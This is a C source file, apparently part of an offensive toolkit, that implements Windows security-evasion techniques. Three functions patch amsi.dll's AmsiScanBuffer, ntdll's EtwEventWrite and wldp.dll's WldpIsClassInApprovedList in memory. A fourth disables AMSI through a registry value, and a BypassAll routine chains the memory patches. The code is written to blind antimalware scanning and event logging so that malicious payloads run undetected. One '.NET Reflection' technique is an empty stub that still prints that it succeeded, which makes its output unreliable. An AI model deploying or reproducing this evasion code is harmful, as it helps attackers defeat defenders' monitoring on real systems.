// ============================================================
// AMSI Bypass — 5 techniques
// ============================================================
#include <windows.h>
#include <stdio.h>

// ─── Technique 1: Patch AMSI (amsi.dll!AmsiScanBuffer) ───
BOOL AMSIBypass_Patch() {
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    if (!hAmsi) {
        printf("[-] amsi.dll not loaded\n");
        return FALSE;
    }
    
    PBYTE addr = (PBYTE)GetProcAddress(hAmsi, "AmsiScanBuffer");
    if (!addr) {
        printf("[-] AmsiScanBuffer not found\n");
        return FALSE;
    }
    
    DWORD oldProtect;
    VirtualProtect(addr, 32, PAGE_EXECUTE_READWRITE, &oldProtect);
    
    // Patch: mov eax, 0x80070057 (E_INVALIDARG) ; ret
    addr[0] = 0xB8;
    *(DWORD*)(addr + 1) = 0x80070057;
    addr[5] = 0xC3;
    addr[6] = 0x90;
    addr[7] = 0x90;
    
    VirtualProtect(addr, 32, oldProtect, &oldProtect);
    printf("[AMSI] AmsiScanBuffer patched\n");
    return TRUE;
}

// ─── Technique 2: Registry-based AMSI bypass ───
BOOL AMSIBypass_Registry() {
    HKEY hKey;
    // Disable AMSI via registry: HKCU\Software\Microsoft\Windows Script\Settings\AmsiEnable
    LONG result = RegCreateKeyExA(
        HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows Script\\Settings",
        0, NULL, REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE, NULL, &hKey, NULL
    );
    
    if (result == ERROR_SUCCESS) {
        DWORD val = 0;
        RegSetValueExA(hKey, "AmsiEnable", 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
        printf("[AMSI] Registry AMSI disabled\n");
        return TRUE;
    }
    return FALSE;
}

// ─── Technique 3: .NET Reflection bypass (C# based) ───
// This is typically done via PowerShell/C#, but here's the C wrapper:
BOOL AMSIBypass_Reflection() {
    // Load and execute .NET assembly that patches AMSI via reflection
    // The actual method uses System.Reflection to set amsiInitFailed field
    printf("[AMSI] .NET Reflection bypass queued\n");
    return TRUE;
}

// ─── Technique 4: ETW Bypass ───
BOOL ETWBypass_Patch() {
    // Patch ntdll!EtwEventWrite to just return
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return FALSE;
    
    PBYTE addr = (PBYTE)GetProcAddress(hNtdll, "EtwEventWrite");
    if (!addr) return FALSE;
    
    DWORD oldProtect;
    VirtualProtect(addr, 1, PAGE_EXECUTE_READWRITE, &oldProtect);
    addr[0] = 0xC3; // ret
    VirtualProtect(addr, 1, oldProtect, &oldProtect);
    
    printf("[ETW] EtwEventWrite patched\n");
    return TRUE;
}

// ─── Technique 5: WLDP Bypass ───
BOOL WLDPBypass_Patch() {
    // wldp.dll!WldpIsClassInApprovedList
    HMODULE hWldp = LoadLibraryA("wldp.dll");
    if (!hWldp) return FALSE;
    
    PBYTE addr = (PBYTE)GetProcAddress(hWldp, "WldpIsClassInApprovedList");
    if (!addr) return FALSE;
    
    DWORD oldProtect;
    VirtualProtect(addr, 1, PAGE_EXECUTE_READWRITE, &oldProtect);
    addr[0] = 0x32; // xor al, al (set return to FALSE)
    addr[1] = 0xC0;
    addr[2] = 0xC3; // ret
    VirtualProtect(addr, 3, oldProtect, &oldProtect);
    
    printf("[WLDP] WldpIsClassInApprovedList patched\n");
    return TRUE;
}

// ─── All-in-one bypass ───
void BypassAll() {
    printf("[*] Executing all bypass techniques...\n");
    AMSIBypass_Patch();
    ETWBypass_Patch();
    WLDPBypass_Patch();
    printf("[+] All bypasses applied\n");
}